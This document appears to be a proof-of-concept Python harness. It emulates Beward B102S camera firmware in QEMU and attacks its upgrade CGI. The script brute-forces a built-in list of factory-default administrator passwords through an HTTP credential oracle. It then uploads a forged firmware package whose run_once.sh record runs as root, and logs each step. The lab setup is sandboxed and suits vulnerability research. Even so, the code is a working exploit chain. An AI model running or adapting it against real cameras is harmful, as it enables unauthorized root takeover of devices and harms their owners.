#!/usr/bin/env python3
"""Boot the unmodified Beward B102S firmware in qemu-system-arm and drive the upgrade CGI of the
live vendor ix3000 daemon (full-system emulation, level 1).

    python3 run_poc.py --initrd virt.cpio.gz --out <rundir> [--poc poc.udx] [--bad bad.udx]
                       [--user admin --pwd <pw>] [--cmds guest_cmds.txt] [--no-poc] [--extra-pwd a,b,c]

Scenario (everything is logged verbatim to <rundir>/probes.txt, <rundir>/console.log and
<rundir>/application.log):
  1. wait until the guest reports the vendor web server listening (`=== LAB: HTTP window ===`)
  2. GET / and GET /login.asp                        (unauthenticated reachability)
  3. POST the PoC package WITHOUT credentials        (expected: rejected, the CGI needs Administrator)
  4. find the factory-default Administrator account  (GET /cgi-bin/upgrade_cgi?user=..&pwd=.. oracle)
  5. POST a package with a wrong declared length     (negative control, "file length not match")
  6. POST the forged PoC package                     (accepted: run_once.sh record executed as root)
  7. inspect the guest through the virtio-serial command channel, then power off

The QEMU process is always terminated on exit; the guest can only reach 127.0.0.1 (restrict=on).
"""
import argparse
import hashlib
import json
import os
import pathlib
import re
import shlex
import signal
import socket
import subprocess
import sys
import tempfile
import time

KERNEL = pathlib.Path.home() / 'datasets/kernels/arm_virt/vmlinuz-6.1.0-50-armmp'
GUEST_IP = '192.168.0.99'
BOUNDARY = '----B02SB0UNDARY'
DEFAULT_PWDS = ['', 'admin', '12345', '123456', 'password', 'beward', 'root', '666666', '888888', '9999',
                'meinsm', 'admin123', '1234', '111111', '000000', 'pass', 'test', 'system', 'administrator',
                'service', 'support', '12345678', 'abcd1234', 'welcome', 'admin1234', '123123', '1111']


def free_ports(n):
    holds, ports = [], []
    for _ in range(n):
        s = socket.socket()
        s.bind(('127.0.0.1', 0))
        holds.append(s)
        ports.append(s.getsockname()[1])
    return holds, ports


class Vm:
    def __init__(self, out, initrd):
        self.out, self.p = out, None
        self.holds, (self.port,) = free_ports(1)
        self.console, self.applog = out / 'console.log', out / 'application.log'
        # AF_UNIX paths are limited to 107 bytes and the report directory is long: keep the socket short-lived in $TMPDIR
        self.sockdir = pathlib.Path(tempfile.mkdtemp(prefix='b02-23-cmd-', dir=tempfile.gettempdir()))
        self.sockpath = self.sockdir / 'c.sock'
        self.args = ['qemu-system-arm', '-M', 'virt', '-cpu', 'cortex-a15', '-accel', 'tcg', '-m', '256M', '-smp', '1',
                     '-nodefaults', '-no-reboot', '-display', 'none', '-monitor', 'none', '-serial', 'file:%s' % self.console,
                     '-kernel', str(KERNEL), '-initrd', str(initrd),
                     '-append', 'console=ttyAMA0,115200 rdinit=/init panic=-1 loglevel=7',
                     '-netdev', 'user,id=net0,restrict=on,net=192.168.0.0/24,host=192.168.0.2,'
                               'hostfwd=tcp:127.0.0.1:%d-%s:80' % (self.port, GUEST_IP),
                     '-device', 'virtio-net-device,netdev=net0,mac=52:54:00:02:23:01',
                     '-device', 'virtio-serial-device,id=vserial',
                     '-chardev', 'file,id=applog,path=%s' % self.applog,
                     '-device', 'virtserialport,bus=vserial.0,nr=1,chardev=applog,name=lab.log',
                     '-chardev', 'socket,id=cmdch,path=%s,server=on,wait=off' % self.sockpath,
                     '-device', 'virtserialport,bus=vserial.0,nr=2,chardev=cmdch,name=lab.cmd']
        self.start = None
        self.qlog = (out / 'qemu.log').open('wb', buffering=0)

    def launch(self):
        self.qlog.write(('$ ' + shlex.join(self.args) + '\n').encode())
        for s in self.holds:
            s.close()
        self.p = subprocess.Popen(self.args, stdin=subprocess.DEVNULL, stdout=self.qlog, stderr=subprocess.STDOUT,
                                  start_new_session=True)
        self.start = time.monotonic()
        self.qlog.write(('pid=%d\n' % self.p.pid).encode())
        return self

    def alive(self):
        return self.p is not None and self.p.poll() is None

    def console_text(self):
        try:
            return self.console.read_bytes().decode('utf-8', 'replace').replace('\r', '')
        except FileNotFoundError:
            return ''

    def app_text(self):
        try:
            return self.applog.read_bytes().decode('utf-8', 'replace').replace('\r', '')
        except FileNotFoundError:
            return ''

    def wait_console(self, needle, timeout):
        end = time.monotonic() + timeout
        while time.monotonic() < end:
            if needle in self.console_text():
                return time.monotonic() - self.start
            if not self.alive():
                return None
            time.sleep(0.5)
        return None

    def close(self):
        if self.alive():
            self.p.terminate()
            try:
                self.p.wait(timeout=10)
            except subprocess.TimeoutExpired:
                self.p.kill()
                self.p.wait()
        if self.p is not None:
            self.qlog.write(('qemu rc=%s elapsed=%.2f\n' % (self.p.returncode, time.monotonic() - self.start)).encode())
        self.qlog.close()
        for leftover in (self.sockpath, self.sockdir):
            try:
                leftover.unlink() if leftover.is_file() or leftover.is_socket() else leftover.rmdir()
            except OSError:
                pass


class Guest:
    """One-line command channel: lines are executed by /bin/sh in the guest (see poc/emu/guest/lab/boot)."""

    def __init__(self, vm):
        self.vm, self.n = vm, 0
        self.sock = socket.socket(socket.AF_UNIX)
        self.sock.connect(str(vm.sockpath))
        time.sleep(0.3)

    def cmd(self, line, timeout=30):
        self.n += 1
        self.sock.sendall((line + '\n').encode())
        end, text = time.monotonic() + timeout, ''
        while time.monotonic() < end:
            text = self.vm.console_text()
            m = re.search(r'=== LAB: cmd#%d: (.*?)\n(.*?)=== LAB: cmd#%d rc=(\d+) ===' % (self.n, self.n), text, re.S)
            if m:
                return int(m.group(3)), m.group(2)
            time.sleep(0.3)
        return None, 'TIMEOUT waiting for cmd#%d\n' % self.n


def request(method, target, body=b'', ctype=None, cookie=None):
    head = '%s %s HTTP/1.0\r\nHost: %s\r\n' % (method, target, GUEST_IP)
    if ctype:
        head += 'Content-Type: %s\r\n' % ctype
    if cookie:
        head += 'Cookie: %s\r\n' % cookie
    if body or method == 'POST':
        head += 'Content-Length: %d\r\n' % len(body)
    head += 'Connection: close\r\n\r\n'
    return head.encode('ascii') + body


def multipart(field, filename, data):
    body = (('--%s\r\nContent-Disposition: form-data; name="%s"; filename="%s"\r\n'
             'Content-Type: application/octet-stream\r\n\r\n' % (BOUNDARY, field, filename)).encode('ascii')
            + data + ('\r\n--%s--\r\n' % BOUNDARY).encode('ascii'))
    return body, 'multipart/form-data; boundary=%s' % BOUNDARY


def exchange(port, raw, timeout=40):
    s = socket.create_connection(('127.0.0.1', port), timeout=timeout)
    s.settimeout(timeout)
    s.sendall(raw)
    out = []
    while True:
        try:
            chunk = s.recv(65536)
        except socket.timeout:
            out.append(b'<<receive timeout>>')
            break
        except ConnectionResetError:
            out.append(b'<<connection reset by peer>>')
            break
        if not chunk:
            break
        out.append(chunk)
    s.close()
    return b''.join(out)


def status_of(resp):
    line = resp.split(b'\r\n', 1)[0]
    m = re.search(rb'HTTP/\d\.\d (\d+)', line)
    return int(m.group(1)) if m else None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--initrd', required=True, type=pathlib.Path)
    ap.add_argument('--out', required=True, type=pathlib.Path)
    ap.add_argument('--poc', type=pathlib.Path)
    ap.add_argument('--bad', type=pathlib.Path)
    ap.add_argument('--user', default='admin')
    ap.add_argument('--pwd')
    ap.add_argument('--extra-pwd', default='')
    ap.add_argument('--cmds', type=pathlib.Path, help='extra guest shell commands, one per line (run before poweroff)')
    ap.add_argument('--no-poc', action='store_true')
    ap.add_argument('--no-poweroff', action='store_true', help='debug: leave QEMU running (caller must kill pid)')
    ap.add_argument('--boot-timeout', type=int, default=240)
    a = ap.parse_args()
    a.out.mkdir(parents=True, exist_ok=True)
    logf = (a.out / 'probes.txt').open('w', buffering=1)
    summary = {'poc': None, 'bad': None, 'steps': []}

    def log(text):
        logf.write(text if text.endswith('\n') else text + '\n')

    def step(name, **kv):
        kv['step'] = name
        kv['t'] = round(time.monotonic() - vm.start, 1)
        summary['steps'].append(kv)
        log('--- step %s (t=%.1fs) %s' % (name, kv['t'], json.dumps({k: v for k, v in kv.items() if k not in ('step', 't')})))

    def upload(label, path, query):
        data = path.read_bytes()
        body, ctype = multipart(path.name, path.name, data)
        raw = request('POST', '/cgi-bin/upgrade_cgi?%s' % query if query else '/cgi-bin/upgrade_cgi', body, ctype)
        log('\n### %s: POST /cgi-bin/upgrade_cgi%s  (%s, %d bytes, sha256 %s)'
            % (label, '?' + query if query else '', path.name, len(data), hashlib.sha256(data).hexdigest()))
        log('$ qemu hostfwd 127.0.0.1:%d -> %s:80 ; request head:\n%s' % (vm.port, GUEST_IP,
            raw.split(b'\r\n\r\n', 1)[0].decode('ascii', 'replace')))
        t0 = time.monotonic()
        resp = exchange(vm.port, raw)
        log('--- response (%.2fs, %d bytes):\n%s' % (time.monotonic() - t0, len(resp), resp[:600].decode('utf-8', 'replace')))
        return {'http_status': status_of(resp), 'response': resp[:300].decode('utf-8', 'replace'), 'seconds': round(time.monotonic() - t0, 2),
                'package_bytes': len(data), 'package_sha256': hashlib.sha256(data).hexdigest()}

    for sig in (signal.SIGTERM, signal.SIGHUP, signal.SIGINT):
        signal.signal(sig, lambda s, f: sys.exit(128 + s))
    vm = Vm(a.out, a.initrd).launch()
    guest = None
    try:
        t = vm.wait_console('=== LAB: HTTP window ===', a.boot_timeout)
        step('boot', http_window_after_s=t, qemu_pid=vm.p.pid, host_port=vm.port,
             pid1='bin/busybox' if '=== LAB: PID 1 ===\n/bin/busybox\ninit' in vm.console_text() else '?')
        if t is None:
            raise SystemExit('guest did not reach the HTTP window')
        time.sleep(2)
        # the daemon opens :80 a moment before its request loop is ready: retry the first probes
        for attempt in range(8):
            try:
                probe = exchange(vm.port, request('GET', '/'), timeout=8)
                if b'HTTP/' in probe:
                    break
            except (ConnectionResetError, ConnectionRefusedError, OSError):
                pass
            time.sleep(2)
        log('(first GET / needed %d attempt(s); the last pre-check response was: %r)' % (attempt + 1, probe[:60]))
        for target in ('/', '/login.asp'):
            resp = exchange(vm.port, request('GET', target))
            log('\n### GET %s\n--- response:\n%s' % (target, resp[:400].decode('utf-8', 'replace')))
            step('get ' + target, http_status=status_of(resp), bytes=len(resp))
        guest = Guest(vm)
        if not a.no_poc and a.poc:
            r = upload('unauthenticated upload of the PoC package (no user/pwd)', a.poc, '')
            step('upload_without_credentials', **r)
            pwd = a.pwd
            if pwd is None:
                cands = DEFAULT_PWDS + [p for p in a.extra_pwd.split(',') if p]
                for cand in cands:
                    resp = exchange(vm.port, request('GET', '/cgi-bin/upgrade_cgi?user=%s&pwd=%s&0.4177195' % (a.user, cand)))
                    st = status_of(resp)
                    log('\n### credential oracle GET /cgi-bin/upgrade_cgi?user=%s&pwd=%s&0.4177195\n--- response:\n%s'
                        % (a.user, cand or '<empty>', resp[:200].decode('utf-8', 'replace')))
                    if st != 401:
                        pwd = cand
                        step('factory_default_admin_found', user=a.user, password=pwd or '<empty>', http_status=st, tried=cands.index(cand) + 1)
                        break
                if pwd is None:
                    step('factory_default_admin_found', user=a.user, password=None, tried=len(cands))
            query = 'user=%s&pwd=%s&0.9133704' % (a.user, pwd)
            if a.bad:
                r = upload('negative control: same records but hdr[0x14]=99999 (actual %d), Administrator credentials'
                           % a.bad.stat().st_size, a.bad, query)
                step('upload_bad_length', **r)
                summary['bad'] = r
                time.sleep(3)
            if pwd is not None:
                r = upload('PoC: forged .udx with run_once.sh record, Administrator credentials', a.poc, query)
                step('upload_poc', **r)
                summary['poc'] = r
                time.sleep(6)
        if a.cmds:
            for line in a.cmds.read_text().splitlines():
                if line.strip() and not line.startswith('#'):
                    rc, outp = guest.cmd(line)
                    log('\n### guest command: %s\n%s--- rc=%s' % (line, outp, rc))
        app = vm.app_text()
        keys = [k for k in ('Ready SS_NETMAIN_Update_PathFileEx', 'file length not match', 'B02-23 POC MARKER',
                            'SS_NETMAIN_Update_PathFileEx :run_once.sh success', 'UPDATE PathFileEx DONE!',
                            'Upload was successful', 'LAB SHIM: reboot requested') if k in app]
        step('application_log_keys', found=keys)
        log('\n### application.log key lines:\n' + '\n'.join(
            'application.log:%d: %s' % (i + 1, l) for i, l in enumerate(app.splitlines())
            if any(k in l for k in ('SS_NETMAIN_Update', 'UPDATE PathFileEx', 'upgrade_cgi', 'B02-23 POC', 'LAB SHIM',
                                    'file length', 'UpdateFileFun', 'Filename='))))
    finally:
        if not a.no_poweroff:
            if guest is not None and vm.alive():
                guest.cmd('/lab/busybox poweroff -f', timeout=10)
                try:
                    vm.p.wait(timeout=25)
                except subprocess.TimeoutExpired:
                    pass
            vm.close()
        logf.close()
        summary['qemu_powered_down'] = 'reboot: Power down' in vm.console_text()
        (a.out / 'summary.json').write_text(json.dumps(summary, indent=2) + '\n')
    print(json.dumps(summary, indent=2))


if __name__ == '__main__':
    main()
